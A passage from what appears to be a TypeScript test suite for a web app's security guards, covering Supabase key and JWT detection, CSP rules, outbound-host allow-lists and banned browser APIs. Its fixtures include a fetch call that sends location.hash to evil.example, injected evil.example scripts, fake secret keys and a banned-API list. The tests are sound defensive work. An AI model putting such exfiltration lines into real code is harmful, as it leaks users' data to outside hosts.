    expect(count(G.scanPublishableKey(`// sb_publishable_ goes in the config only`, "src/lib/x.ts"))).toBe(1);
    expect(G.scanPublishableKey("const k = 1;", "src/lib/x.ts")).toEqual([]);
  });
});

describe("Supabase publishable key and supabase-js (dist)", () => {
  const lib = 'const c="supabase-js-web";fetch(u+"/auth/v1/token");';
  const mk = (extra: ReturnType<typeof entry>[], indexJs = 'const a=1;export{a};') => [
    entry("index.html", '<!doctype html><script type="module" src="/assets/index-aaa.js"></script><link rel="modulepreload" href="/assets/vendor-bbb.js">'),
    entry("assets/index-aaa.js", indexJs),
    entry("assets/vendor-bbb.js", "export const v=1;"),
    ...extra,
  ];
  const ids = (e: ReturnType<typeof entry>[]) => G.distSupabaseRule(e).violations.length;
  it("passes a lazy auth chunk that holds the key, the host and supabase-js", () => {
    const lazy = entry("assets/auth-ccc.js", `${lib}const k="${fakePublishable}",h="https://${HOST}";`);
    expect(ids(mk([lazy], 'const l=()=>import("./auth-ccc.js");export{l};'))).toBe(0);
    expect(ids(mk([lazy]))).toBe(0);
  });
  it("fails when the main entry holds the key, supabase-js or the host", () => {
    expect(ids(mk([], `const k="${fakePublishable}";`))).toBe(1);
    expect(ids(mk([], lib))).toBe(1);
    expect(ids(mk([], `const h="https://${HOST}";`))).toBe(1);
  });
  it("fails when the key sits in a chunk the entry imports statically", () => {
    const shared = entry("assets/shared-ddd.js", `export const k="${fakePublishable}";`);
    expect(ids(mk([shared], 'import{k}from"./shared-ddd.js";export{k};'))).toBe(1);
    expect(ids(mk([shared], 'export*from"./shared-ddd.js";'))).toBe(1);
    expect(ids(mk([shared], 'import"./shared-ddd.js";'))).toBe(1);
  });
  it("follows chains of static imports and modulepreload links", () => {
    const a = entry("assets/a-111.js", 'import"./b-222.js";');
    const b = entry("assets/b-222.js", lib);
    expect(ids(mk([a, b], 'import"./a-111.js";'))).toBe(1);
    // vendor-bbb.js is reached only through the modulepreload link in index.html
    const preloaded = [mk([])[0]!, mk([])[1]!, entry("assets/vendor-bbb.js", lib)];
    expect(ids(preloaded)).toBe(1);
  });
  it("does not follow a dynamic import()", () => {
    const lazy = entry("assets/lazy-eee.js", lib);
    expect(ids(mk([lazy], 'import("./lazy-eee.js");'))).toBe(0);
  });
  it("fails for the key in html, css, sw.js or a manifest", () => {
    for (const p of ["index.html", "sw.js", "assets/x.css", "manifest.webmanifest"]) {
      const base = mk([]).filter((e) => e.path !== p);
      const html = p === "index.html" ? entry(p, `<script type="module" src="/assets/index-aaa.js"></script><!-- ${fakePublishable} -->`) : entry(p, `/* ${fakePublishable} */`);
      expect(ids([...base, html]), p).toBeGreaterThan(0);
    }
  });
  it("fails when the key is found and no entry script can be identified", () => {
    expect(ids([entry("index.html", "<!doctype html>"), entry("assets/auth-ccc.js", `const k="${fakePublishable}";`)])).toBe(1);
  });
  it("is part of distContentRules, and the clean build still passes", () => {
    expect(G.distContentRules(CLEAN_BUILD).find((r) => r.id === "dist-supabase")?.violations).toEqual([]);
    expect(failing([...CLEAN_BUILD.filter((e) => e.path !== "assets/index-abc123.js"), entry("assets/index-abc123.js", lib)])).toContain("dist-supabase");
  });
  it("finds a key hidden in a data URL inside the main entry", () => {
    const hidden = "data:text/javascript;base64," + Buffer.from(fakePublishable).toString("base64");
    expect(ids(mk([], `const k="${hidden}";`))).toBe(1);
  });
});

describe("Supabase secret keys and JWT literals", () => {
  it("flags sb_secret_ with a 20+ character body, in source scans and in dist", () => {
    expect(count(G.scanSecrets(`const k = "${fakeSecretKey}";`))).toBe(1);
    expect(count(G.scanSecrets(`const k = "sb_secret_${"A1_-".repeat(6)}";`))).toBe(1);
    expect(failing([...CLEAN_BUILD, entry("assets/leak.js", `var k="${fakeSecretKey}";`)])).toContain("dist-secrets");
    expect(failing([...CLEAN_BUILD, entry("assets/leak.js", `var k="data:text/plain;base64,${b64(fakeSecretKey)}";`)])).toContain("dist-secrets");
  });
  it("does not flag the bare prefix or a short body (supabase-js itself contains the bare prefix)", () => {
    expect(G.scanSecrets('if (key.startsWith("sb_secret_")) throw new Error("no");')).toEqual([]);
    expect(G.scanSecrets(`const k = "sb_secret_${"y".repeat(19)}";`)).toEqual([]);
    expect(G.scanSecrets("// sb_secret_ keys never ship")).toEqual([]);
  });
  it("decodes JWT-shaped literals and fails on service_role and anon", () => {
    expect(count(G.scanSecrets(`const k = "${fakeJwt({ iss: "supabase", role: "service_role" })}";`))).toBe(1);
    expect(count(G.scanSecrets(`const k = "${fakeJwt({ iss: "supabase", role: "anon" })}";`))).toBe(1);
    expect(failing([...CLEAN_BUILD, entry("assets/leak.js", `var k="${fakeJwt({ role: "service_role" })}";`)])).toContain("dist-secrets");
  });
  it("lets other JWT payloads and non-JWT dotted text through", () => {
    expect(G.scanSecrets(`const t = "${fakeJwt({ role: "authenticated", sub: "00000000-0000-0000-0000-000000000000" })}";`)).toEqual([]);
    expect(G.scanSecrets('const t = "eyJ.eyJ.x";')).toEqual([]);
    expect(G.scanSecrets('const t = "eyJnotjson12345.eyJnotjson12345.sig";')).toEqual([]);
  });
  it("fails on a literal service_role role claim in any quoting", () => {
    expect(count(G.scanSecrets('{"role":"service_role"}'))).toBe(1);
    expect(count(G.scanSecrets('{ "role" : "service_role" }'))).toBe(1);
    expect(count(G.scanSecrets("const c = { role: 'service_role' };"))).toBe(1);
    expect(count(G.scanSecrets('const s = "{\\"role\\":\\"service_role\\"}";'))).toBe(1);
    expect(G.scanSecrets('{"role":"authenticated"}')).toEqual([]);
    expect(G.scanSecrets('const role = "super_admin";')).toEqual([]);
  });
});

describe("Supabase env names", () => {
  const names = ["SUPABASE_SECRET_KEY", "SUPABASE_SERVICE_ROLE_KEY", "SERVICE_ROLE_KEY", "SUPABASE_JWT_SECRET"];
  it("bans each name as identifier, property or string in code", () => {
    for (const n of names) {
      expect(count(G.scanSupabaseEnvNames(`const k = process.env.${n};`, "src/auth/x.ts")), n).toBe(1);
      expect(count(G.scanSupabaseEnvNames(`const k = env["${n}"];`, "netlify/functions/x.mts")), n).toBe(1);
      expect(count(G.scanServerEnvNames(`const k = "${n}";`, "src/auth/x.ts")), n).toBe(1);
      expect(G.scanServerEnvNames_raw(`var k="${n}"`).length, n).toBe(1);
    }
  });
  it("counts SUPABASE_SERVICE_ROLE_KEY once, not twice", () => {
    expect(count(G.scanSupabaseEnvNames('const k = "SUPABASE_SERVICE_ROLE_KEY";', "x.ts"))).toBe(1);
  });
  it("ignores comments in code and # comments in env files, but not assignments", () => {
    expect(G.scanSupabaseEnvNames("// never set SUPABASE_SECRET_KEY\nexport const a = 1;", "x.ts")).toEqual([]);
    expect(G.scanSupabaseEnvNames("# never set SUPABASE_JWT_SECRET\nOTHER=1\n", ".env.example")).toEqual([]);
    expect(count(G.scanSupabaseEnvNames("SUPABASE_JWT_SECRET=\n", ".env.example"))).toBe(1);
    expect(count(G.scanSupabaseEnvNames('[build.environment]\nSERVICE_ROLE_KEY = "x"\n', "netlify.toml"))).toBe(1);
  });
  it("leaves unrelated names alone", () => {
    expect(G.scanSupabaseEnvNames("const a = process.env.NODE_ENV; const b = SUPABASE_URL_NOT_USED;", "x.ts")).toEqual([]);
  });
  it("bans any VITE_SUPABASE_*, not only secret-looking ones", () => {
    expect(count(G.scanViteSecrets("import.meta.env.VITE_SUPABASE_URL"))).toBe(1);
    expect(count(G.scanViteSecrets("import.meta.env.VITE_SUPABASE_PUBLISHABLE_KEY"))).toBe(1);
    expect(count(G.scanViteSecrets("VITE_SUPABASE_ANON=1"))).toBe(1);
    expect(G.scanViteSecrets("import.meta.env.VITE_APP_TITLE")).toEqual([]);
  });
  it("fails the same names in built output", () => {
    expect(failing([...CLEAN_BUILD, entry("assets/leak.js", 'var e="SUPABASE_SERVICE_ROLE_KEY";')])).toContain("dist-env");
    expect(failing([...CLEAN_BUILD, entry("assets/leak.js", "var e=import.meta.env.VITE_SUPABASE_URL;")])).toContain("dist-env");
  });
});

describe("CSP with the Supabase host", () => {
  const csp = (connect: string) => `[[headers]]\n[headers.values]\nContent-Security-Policy = "default-src 'self'; connect-src ${connect}; img-src 'self' data:; style-src 'self'; script-src 'self'; frame-ancestors 'none'"`;
  const exact = `'self' https://${HOST}`;
  it("accepts exactly connect-src 'self' plus the one host", () => {
    expect(G.scanCsp(csp(exact))).toEqual([]);
  });
  it("fails on the old 'self'-only policy (the host is now required)", () => {
    expect(count(G.scanCsp(csp("'self'")))).toBe(1);
  });
  it("fails on wildcards, scheme sources, a bare * and extra hosts", () => {
    const bad = [
      "'self' https://*.supabase.co", "'self' *.supabase.co", "'self' https:", "'self' wss:", "*", `* https://${HOST}`,
      `${exact} https://accounts.google.com`, `${exact} https://other.example`, `${exact} wss://${HOST}`, `${exact} *`,
      `'self' https://${HOST}.evil.example`, `'self' https://evil-${HOST}`, "'self' https://other-project.supabase.co",
      `https://${HOST}`, `'self' https://${HOST}/auth/v1`, `'self' http://${HOST}`, `${exact} 'unsafe-eval'`, `'self' 'self' https://${HOST}`,
    ];
    for (const b of bad) expect(count(G.scanCsp(csp(b))), b).toBeGreaterThan(0);
  });
  it("fails when connect-src is missing or repeated", () => {
    const missing = csp(exact).replace(`connect-src ${exact}; `, "");
    expect(count(G.scanCsp(missing))).toBe(1);
    expect(count(G.scanCsp(csp(exact).replace("img-src", `connect-src ${exact}; img-src`)))).toBe(1);
  });
  it("fails when the host or a wildcard is smuggled into another directive", () => {
    expect(count(G.scanCsp(csp(exact).replace("img-src 'self' data:", `img-src 'self' data: https://${HOST}`)))).toBe(1);
    expect(count(G.scanCsp(csp(exact).replace("img-src 'self' data:", "img-src 'self' data: https:")))).toBe(1);
    expect(count(G.scanCsp(csp(exact).replace("img-src 'self' data:", "img-src *")))).toBe(1);
    expect(count(G.scanCsp(csp(exact).replace("style-src 'self'", "style-src 'self' *.supabase.co")))).toBeGreaterThan(0);
  });
  it("still enforces the old rules", () => {
    expect(count(G.scanCsp(csp(exact).replace("script-src 'self'", "script-src 'self' 'unsafe-inline'")))).toBeGreaterThan(0);
    expect(count(G.scanCsp(csp(exact).replace("frame-ancestors 'none'", "")))).toBeGreaterThan(0);
  });
});

describe("hidden characters (src/auth/** included)", () => {
  const hidden = ["\u200B", "\u200D", "\u202E", "\u2066", "\u2069", "\uFEFF", "\u00AD", "\u061C", "\u2060", "\u0000", "\u001B", String.fromCodePoint(0xe0041)];
  it("flags each invisible or control character with its code point", () => {
    for (const h of hidden) {
      const v = G.scanHiddenChars(`const a = 1;\nconst b${h} = 2;`);
      expect(count(v), JSON.stringify(h)).toBe(1);
      expect(v[0]?.line).toBe(2);
    }
  });
  it("passes plain text, tabs, CRLF, accents and emoji", () => {
    expect(G.scanHiddenChars("const a = 'caf\u00e9 \ud83d\udcf7';\r\n\tconst b = 2;\n")).toEqual([]);
  });
});

describe("dist-outbound-hosts: the lazy auth chunk's email-link URLs", () => {
  const O = G.LAZY_AUTH_ORIGIN;
  const CONFIRM = `${O}/auth/confirm`;
  const RESET = `${O}/auth/reset-password`;
  // The same composition dist-guards.mjs uses: strip, then host-scan.
  const hostViolations = (text: string, inMain: boolean, file = "dist/assets/auth-abc.js") => G.scanHostsRaw(G.stripLazyAuthUrls(text, inMain), file.replace(/^dist\//, "dist:")).length;

  it("allows exactly the origin and the two URLs outside the main closure", () => {
    expect(hostViolations(`const a="${O}",b="${CONFIRM}",c="${RESET}";`, false)).toBe(0);
    expect(hostViolations(`x=\`${CONFIRM}\`;y='${RESET}'`, false)).toBe(0);
  });
  it("still forbids all three in the main entry's static closure", () => {
    for (const u of [O, CONFIRM, RESET]) expect(hostViolations(`const a="${u}";`, true, "dist/assets/index-abc.js"), u).toBeGreaterThan(0);
  });
  it("forbids anything else on that host, even in a lazy chunk", () => {
    const bad = [
      `${O}/`, `${O}/auth/confirm/`, `${O}/auth/confirm?x=1`, `${O}/auth/confirm#t`, `${O}/auth/callback`, `${O}/login`,
      `${O}/auth/reset-password/x`, `${O}.evil.example`, `${O}-x.example`, `${O}@evil.example`, `${O}:8080`, `${O}/auth/confirmx`,
      `${O}%2f`, "https://other.netlify.app/auth/confirm", `${O}/auth/confirm.js`,
    ];
    for (const u of bad) expect(hostViolations(`const a="${u}";`, false), u).toBeGreaterThan(0);
  });
  it("N-2: never strips the origin when a tab, CR, LF, backslash or ${ follows it", () => {
    for (const tail of ["\t.evil.example", "\r.evil.example", "\n.evil.example", "\\.evil.example", "${x}"]) {
      expect(G.stripLazyAuthUrls(`const a="${O}${tail}";`, false), JSON.stringify(tail)).toContain(O);
    }
    expect(hostViolations(`const a="${O}\t.evil.example";`, false)).toBeGreaterThan(0);
  });
  it("N-3: an upper-case scheme is still scanned", () => {
    expect(G.scanHostsRaw(`const a="HTTPS://evil.example.net/x";`, "dist:assets/auth-abc.js").length).toBeGreaterThan(0);
  });
  it("does not widen the allow-list for other hosts", () => {
    expect(hostViolations(`const a="https://evil.example.net/x";`, false)).toBeGreaterThan(0);
    expect(hostViolations(`const a="https://buy.stripe.com/x";`, false)).toBeGreaterThan(0);
  });
  it("is not applied to html, css, sw.js or the manifest by the rule (they are scanned unstripped)", () => {
    for (const f of ["dist/index.html", "dist/sw.js", "dist/manifest.webmanifest", "dist/assets/x.css"]) {
      expect(G.scanHostsRaw(`"${CONFIRM}"`, f.replace(/^dist\//, "dist:")).length, f).toBeGreaterThan(0);
    }
  });
});

describe("F-1: src/** holds only .ts and .css", () => {
  it("passes .ts, .d.ts and .css and ignores files outside src/", () => {
    expect(G.unexpectedSrcFiles(["src/main.ts", "src/vite-env.d.ts", "src/styles/app.css", "tests/x.js", "public/sw.js", "netlify/functions/a.mts"])).toEqual([]);
  });
  it("fails .js, .mjs, .mts, .cjs, .tsx, .json and files with no extension (negative control)", () => {
    const bad = ["src/auth/client.js", "src/lib/score.mjs", "src/lib/score.mts", "src/a.cjs", "src/a.tsx", "src/a.json", "src/noext", "src/lib/score.ts.js", "src/sw.JS"];
    for (const f of bad) expect(G.unexpectedSrcFiles([f]), f).toEqual([f]);
  });
  it("the real guard script fails when a shadowing file is planted in src/, and passes again after", () => {
    const planted = fileURLToPath(new URL("../../src/zz-guard-negative-control.js", import.meta.url));
    const run = () => spawnSync(process.execPath, ["tests/guards/source-guards.mjs"], { cwd: fileURLToPath(new URL("../..", import.meta.url)), encoding: "utf8" });
    try {
      writeFileSync(planted, "export const x = 1;\n");
      const r = run();
      expect(r.status).toBe(1);
      expect(r.stdout).toMatch(/FAIL\s+src-file-types/);
    } finally {
      rmSync(planted, { force: true });
    }
    expect(run().status).toBe(0);
  }, 30_000);
  it("outbound-hosts parses .js and .mjs source too", () => {
    expect(count(G.scanHostsTs("export const u = 'https://evil.example.net/x';", "src/x.js", "src/x.js"))).toBe(1);
    expect(count(G.scanHostsTs("export const u = 'https://evil.example.net/x';", "src/x.mjs", "src/x.mjs"))).toBe(1);
  });
});

describe("F-5: the /console CSP block", () => {
  const POLICY = (connect: string) => `default-src 'self'; connect-src ${connect}; img-src 'self' data:; style-src 'self'; script-src 'self'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'`;
  const block = (path: string | null, connect: string) => `[[headers]]\n${path ? `  for = "${path}"\n` : ""}  [headers.values]\n    Content-Security-Policy = "${POLICY(connect)}"\n`;
  const SITE = block("/*", `'self' https://${G.SUPABASE_HOST}`);
  const CONSOLE = (p: string) => block(p, "'self'");
  it("accepts the site-wide one-host policy plus strict console blocks", () => {
    expect(G.scanCsp(SITE)).toEqual([]);
    expect(G.scanCsp(`${SITE}\n${CONSOLE("/console")}\n${CONSOLE("/console/*")}`)).toEqual([]);
  });
  it("still requires the site-wide /* policy, exactly the one-host version", () => {
    expect(count(G.scanCsp(`${CONSOLE("/console")}\n${CONSOLE("/console/*")}`))).toBeGreaterThan(0);
    expect(count(G.scanCsp(`${block("/*", "'self'")}\n${CONSOLE("/console")}`))).toBeGreaterThan(0); // site block lost the host
    expect(count(G.scanCsp(`${block("/*", `'self' https://${G.SUPABASE_HOST} https://x.example`)}\n${CONSOLE("/console")}`))).toBeGreaterThan(0);
  });
  it("rejects a console block that names the Supabase host, a wildcard or anything beyond 'self'", () => {
    for (const c of [`'self' https://${G.SUPABASE_HOST}`, "'self' https:", "*", "'self' https://x.example", "'none'"]) {
      expect(count(G.scanCsp(`${SITE}\n${block("/console/*", c)}`)), c).toBeGreaterThan(0);
    }
  });
  it("treats /console/<anything> as a console block, and lets another path use only one of the two policies", () => {
    expect(G.scanCsp(`${SITE}\n${block("/console/deep/path", "'self'")}`)).toEqual([]);
    expect(count(G.scanCsp(`${SITE}\n${block("/console/deep/path", `'self' https://${G.SUPABASE_HOST}`)}`))).toBeGreaterThan(0);
    expect(G.scanCsp(`${SITE}\n${block("/api/*", "'self'")}`)).toEqual([]);
    expect(G.scanCsp(`${SITE}\n${block("/other/*", `'self' https://${G.SUPABASE_HOST}`)}`)).toEqual([]);
    expect(count(G.scanCsp(`${SITE}\n${block("/other/*", "*")}`))).toBeGreaterThan(0);
  });
  it("checks every block, not just the first (a bad second console block is found; the order does not matter)", () => {
    const bad = block("/console/*", `'self' https://${G.SUPABASE_HOST}`);
    expect(count(G.scanCsp(`${CONSOLE("/console")}\n${SITE}\n${bad}`))).toBeGreaterThan(0);
    expect(count(G.scanCsp(`${bad}\n${SITE}`))).toBeGreaterThan(0);
    expect(G.scanCsp(`${CONSOLE("/console")}\n${SITE}`)).toEqual([]);
  });
  it("rejects a loosened console block (unsafe-inline) and a policy for any other path", () => {
    const loose = block("/console", "'self'").replace("script-src 'self'", "script-src 'self' 'unsafe-inline'");
    expect(count(G.scanCsp(`${SITE}\n${loose}`))).toBeGreaterThan(0);
    expect(count(G.scanCsp(`${SITE}\n${block("/api/*", "'self' https://x.example")}`))).toBeGreaterThan(0);
    expect(count(G.scanCsp(`${SITE}\n${SITE}`))).toBeGreaterThan(0); // two site-wide blocks
  });
});

describe("F-G3: auth-isolation", () => {
  const dyn = "const m = () => import('../auth/pages/index');";
  it("allows the loader's dynamic import of src/auth/**", () => {
    expect(G.scanAuthIsolation(dyn, "src/pages/auth.ts")).toEqual([]);
  });
  it("allows the loader's dynamic import of supabase-config", () => {
    expect(G.scanAuthIsolation("const c = () => import('../content/supabase-config');", "src/pages/auth.ts")).toEqual([]);
  });
  it("refuses a static import in the loader", () => {
    expect(G.scanAuthIsolation("import { mountAuthPage } from '../auth/pages/index';", "src/pages/auth.ts")).toHaveLength(1);
    expect(G.scanAuthIsolation("export * from '../auth/oauth';", "src/pages/auth.ts")).toHaveLength(1);
  });
  it("refuses any other file, static or dynamic", () => {
    expect(G.scanAuthIsolation(dyn, "src/pages/home.ts")).toHaveLength(1);
    expect(G.scanAuthIsolation("import { SUPABASE_URL } from './content/supabase-config';", "src/main.ts")).toHaveLength(1);
    expect(G.scanAuthIsolation("import { x } from './auth/oauth.ts';", "src/main.ts")).toHaveLength(1);
    expect(G.scanAuthIsolation("import { x } from '../../auth/oauth';", "src/components/deep/a.ts")).toHaveLength(1);
    expect(G.scanAuthIsolation("import { a } from '../content/supabase-config.ts';", "src/lib/x.ts")).toHaveLength(1);
  });
  it("refuses another page importing the loader's target (sw.ts included)", () => {
    expect(G.scanAuthIsolation("import('./auth/pages/index')", "src/sw.ts")).toHaveLength(1);
  });
  it("lets files inside src/auth/** and supabase-config itself import freely", () => {
    expect(G.scanAuthIsolation("import { a } from './client'; import { u } from '../content/supabase-config';", "src/auth/oauth.ts")).toEqual([]);
    expect(G.scanAuthIsolation("import { b } from '../oauth';", "src/auth/pages/google.ts")).toEqual([]);
  });
  it("ignores type-only imports and unrelated modules (a look-alike name is not auth)", () => {
    expect(G.scanAuthIsolation("import type { T } from '../auth/copy';", "src/pages/home.ts")).toEqual([]);
    expect(G.scanAuthIsolation("import { a } from '../lib/authority'; import { b } from '../content/supabase-config-x';", "src/pages/home.ts")).toEqual([]);
  });
});

describe("D-010 reply closure: imports (R1-12)", () => {
  const f = "src/reply/main.ts";
  it("allows imports inside src/reply/ (type-only too)", () => {
    expect(G.scanReplyImports("import { A } from './copy'; import type { B } from './parse'; export * from './config.ts';", f)).toEqual([]);
  });
  it.each([
    ["a proposable lib", "import { x } from '../lib/pricing';"],
    ["a component", "import { x } from '../components/dom';"],
    ["a type-only import outside", "import type { T } from '../lib/contracts';"],
    ["an npm package", "import { z } from 'zod';"],
    ["a node module", "import fs from 'node:fs';"],
    ["a re-export outside", "export { a } from '../content/copy';"],
    ["a dynamic import", "const m = () => import('./copy');"],
    ["a path that climbs out and back", "import { x } from '../reply/../lib/a';"],
    ["a look-alike folder", "import { x } from '../reply-notes/a';"],
  ])("refuses %s", (_n, src) => {
    expect(count(G.scanReplyImports(src, f))).toBeGreaterThan(0);
  });
});

describe("D-010 reply closure: who may import link.ts", () => {
  const imp = "import { buildReplyLink } from '../reply/link';";
  it("allows the two named files", () => {
    expect(G.scanReplyLinkImporters(imp, "src/components/booking-state.ts")).toEqual([]);
    expect(G.scanReplyLinkImporters("import { buildReplyLink } from '../reply/link.ts';", "src/lib/booking-schema.ts")).toEqual([]);
  });
  it("refuses any other file, including a dynamic import and a re-export", () => {
    expect(G.scanReplyLinkImporters(imp, "src/pages/book.ts")).toHaveLength(1);
    expect(G.scanReplyLinkImporters("import('../reply/link')", "src/pages/home.ts")).toHaveLength(1);
    expect(G.scanReplyLinkImporters("export * from './reply/link';", "src/main.ts")).toHaveLength(1);
    expect(G.scanReplyLinkImporters(imp.replace("../reply", "../../reply"), "src/components/deep/x.ts")).toHaveLength(1);
  });
  it("lets type-only imports and other reply modules through", () => {
    expect(G.scanReplyLinkImporters("import type { ReplyAction } from '../reply/link';", "src/pages/book.ts")).toEqual([]);
    expect(G.scanReplyLinkImporters("import { REPLY_PATH } from '../reply/config';", "src/pages/book.ts")).toEqual([]);
  });
});

describe("D-010 reply closure: banned APIs (R1-12)", () => {
  const bad = (src: string) => G.scanReplyBannedApis(src, "src/reply/main.ts");
  it.each([
    ["fetch", "fetch('/x');"],
    ["window.fetch", "window.fetch('/x');"],
    ["XMLHttpRequest", "new XMLHttpRequest();"],
    ["sendBeacon", "navigator.sendBeacon('/x', 'y');"],
    ["WebSocket", "new WebSocket('wss://x');"],
    ["localStorage", "localStorage.setItem('a', 'b');"],
    ["sessionStorage", "sessionStorage.getItem('a');"],
    ["indexedDB", "indexedDB.open('a');"],
    ["setTimeout", "setTimeout(() => 1, 5);"],
    ["setInterval", "setInterval(() => 1, 5);"],
    ["innerHTML", "document.body.innerHTML = '<b>x</b>';"],
    ["outerHTML", "el.outerHTML = 'x';"],
    ["insertAdjacentHTML", "el.insertAdjacentHTML('beforeend', 'x');"],
    ["document.write", "document.write('x');"],
    ["document.cookie", "const c = document.cookie;"],
    ["caches", "caches.open('a');"],
    ["BroadcastChannel", "new BroadcastChannel('a');"],
    ["postMessage", "window.postMessage('a', '*');"],
    ["eval", "eval('1');"],
    ["new Function", "new Function('return 1');"],
    ["window.open", "window.open('mailto:a@b.co');"],
    ["location.assign", "location.assign('/x');"],
    ["location.replace", "location.replace('/x');"],
    ["location.href =", "location.href = 'mailto:a@b.co';"],
    ["window.location =", "window.location = 'x';"],
    ["dynamic import", "import('./a');"],
    ["string-keyed access", "window['fetch']('/x');"],
    ["computed access on window", "window[name]('/x');"],
    ["globalThis", "globalThis.f;"],
    ["service worker", "navigator.serviceWorker.register('/sw.js');"],
  ])("flags %s", (_n, src) => {
    expect(count(bad(src))).toBeGreaterThan(0);
  });
  it("accepts what the reply page really does", () => {
    const ok = [
      "// fetch, setTimeout and innerHTML in a comment are fine",
      "const hash = location.hash;",
      "history.replaceState(null, '', '/reply');",
      "const p = document.createElement('p'); p.textContent = 'we never fetch anything or use localStorage';",
      "const o = { fetch: 1, setTimeout: 2 }; export const k = o;",
      "const t = TEMPLATES[key]; const first = parts[0];",
      "anchor.setAttribute('href', draft.href);",
    ].join("\n");
    expect(bad(ok)).toEqual([]);
  });
});

describe("D-010 reply.html and reply.css", () => {
  const page = (body: string) => `<!doctype html><html><head><link rel="stylesheet" href="/src/reply/reply.css" /></head><body><main id="reply">${body}</main><script type="module" src="/src/reply/main.ts"></script></body></html>`;
  it("accepts the real shape", () => {
    expect(G.scanReplyHtml(page("<noscript><p>No JS</p></noscript>"))).toEqual([]);
  });
  it.each([
    ["an inline script", page("<script>alert(1)</script>")],
    ["a script from another folder", page("").replace("/src/reply/main.ts", "/src/main.ts")],
    ["an external script", page("").replace("/src/reply/main.ts", "https://evil.example/a.js")],
    ["a stylesheet from the app", page("").replace("/src/reply/reply.css", "/src/styles/tokens.css")],
    ["a link", page('<a href="/console">Console</a>')],
    ["a form", page('<form action="/x"></form>')],
    ["an image", page('<img src="/x.png">')],
    ["an iframe", page('<iframe src="/console"></iframe>')],
    ["a base tag", page('<base href="https://evil.example/">')],
    ["a style attribute", page('<p style="color:red">x</p>')],
    ["a meta refresh", page('<meta http-equiv="refresh" content="0;url=/x">')],
  ])("refuses %s", (_n, html) => {
    expect(count(G.scanReplyHtml(html))).toBeGreaterThan(0);
  });
  it("css: refuses @import and url()", () => {
    expect(G.scanReplyCss(".a{color:red}/* url(x) @import */")).toEqual([]);
    expect(count(G.scanReplyCss("@import 'x.css';"))).toBe(1);
    expect(count(G.scanReplyCss(".a{background:url(https://evil.example/x.png)}"))).toBe(1);
  });
});

describe("D-010 reply dist closure (shared config chunk accepted, anything else refused)", () => {
  const polyfill = '(function(){const o=document.createElement("link").relList;if(o&&o.supports&&o.supports("modulepreload"))return;const s=e=>{fetch(e.href,{})};for(const e of document.querySelectorAll(\'link[rel="modulepreload"]\'))s(e)})();';
  const cfg = `${polyfill}const i="https://photobooking-beltram.netlify.app",c="/reply";export{i as M,c as b};`;
  const META = `<meta http-equiv="Content-Security-Policy" content="${G.REPLY_CSP.replace("; frame-ancestors 'none'", "")}">`;
  const sha = createHash("sha256").update(polyfill).digest("hex");
  const html = META + '<script type="module" crossorigin src="/assets/reply-AAA.js"></script><link rel="modulepreload" crossorigin href="/assets/config-BBB.js"><link rel="stylesheet" crossorigin href="/assets/reply-CCC.css">';
  const build = (over: Record<string, string> = {}, drop: string[] = []) =>
    Object.entries({
      "reply.html": html,
      "assets/reply-AAA.js": 'import{M as a}from"./config-BBB.js";document.getElementById("reply").textContent=a;',
      "assets/config-BBB.js": cfg,
      "assets/reply-CCC.css": ".reply{color:#111}",
      "index.html": '<script type="module" src="/assets/index-ZZZ.js"></script>',
      "assets/index-ZZZ.js": 'import{M as a}from"./config-BBB.js";fetch("/api/forecast");',
      ...over,
    }).filter(([p]) => !drop.includes(p)).map(([path, text]) => ({ path, bytes: Buffer.from(text) }));
  const run = (over?: Record<string, string>, drop?: string[], foreignLiterals: string[] = []) =>
    G.distReplyRule(build(over, drop), { polyfillSha256: sha, foreignLiterals }).violations.map((v) => v.message);

  it("passes the real shape: its own chunk plus the shared constants chunk with Vite's polyfill", () => {
    expect(run()).toEqual([]);
  });
  it("does not look at index.html's own chunk (it may use fetch)", () => {
    expect(run({ "assets/index-ZZZ.js": 'fetch("/api/console/x");' })).toEqual([]);
  });
  it.each([
    ["fetch in the entry", { "assets/reply-AAA.js": 'import{M as a}from"./config-BBB.js";fetch("/x");' }],
    ["fetch in the shared chunk beyond the polyfill", { "assets/config-BBB.js": `${cfg}fetch("/x");` }],
    ["a timer", { "assets/reply-AAA.js": 'import{M as a}from"./config-BBB.js";setTimeout(()=>1,5);' }],
    ["localStorage", { "assets/reply-AAA.js": 'import{M as a}from"./config-BBB.js";localStorage.a=1;' }],
    ["innerHTML", { "assets/reply-AAA.js": 'import{M as a}from"./config-BBB.js";x.innerHTML=a;' }],
    ["a dynamic import", { "assets/reply-AAA.js": 'import{M as a}from"./config-BBB.js";import("./x.js");' }],
    ["booking code in the shared chunk", { "assets/config-BBB.js": `${cfg}const f="form-name";` }],
    ["a Payment Link", { "assets/config-BBB.js": `${cfg}const p="https://buy.stripe.com/abc";` }],
    ["an API path", { "assets/reply-AAA.js": 'import{M as a}from"./config-BBB.js";const u="/api/console/jobs";' }],
    ["a CSS url()", { "assets/reply-CCC.css": ".a{background:url(/x.png)}" }],
  ])("refuses %s", (_n, over) => {
    expect(run(over).length).toBeGreaterThan(0);
  });
  it("refuses a shared chunk that is not named for a reply module", () => {
    const chunk = { "reply.html": html.replace("config-BBB", "pages-BBB"), "assets/pages-BBB.js": cfg, "assets/reply-AAA.js": 'import{M as a}from"./pages-BBB.js";a;' };
    expect(run(chunk, ["assets/config-BBB.js"]).some((m) => m.includes("not named for a reply module"))).toBe(true);
  });
  it("refuses a closure that grew past the size limit", () => {
    expect(run({ "assets/config-BBB.js": `${cfg}const pad="${"x".repeat(G.REPLY_DIST_MAX_BYTES)}";` }).some((m) => m.includes("limit"))).toBe(true);
  });
  it("refuses an external or off-assets reference and a missing file", () => {
    expect(run({ "reply.html": html.replace("/assets/reply-AAA.js", "https://evil.example/a.js") }).length).toBeGreaterThan(0);
    expect(run({ "reply.html": html.replace("/assets/reply-AAA.js", "/assets/../index.js") }).length).toBeGreaterThan(0);
    expect(run({}, ["assets/config-BBB.js"]).some((m) => m.includes("missing"))).toBe(true);
    expect(run({ "reply.html": html + "<script>1</script>" }).length).toBeGreaterThan(0);
  });
  it("C-1: a polyfill-shaped block that is not Vite's pinned one gets no fetch exemption", () => {
    const sneaky = cfg.replace("fetch(e.href,{})", 'fetch("//evil.example/"+location.hash)');
    expect(run({ "assets/config-BBB.js": sneaky }).some((m) => m.includes("not Vite's pinned one"))).toBe(true);
    expect(G.distReplyRule(build(), { polyfillSha256: "0".repeat(64) }).violations.length).toBeGreaterThan(0);
    expect(G.VITE_POLYFILL_SHA256).toMatch(/^[0-9a-f]{64}$/);
  });
  it("C-1: a literal from source outside src/reply/ in a reply chunk is refused", () => {
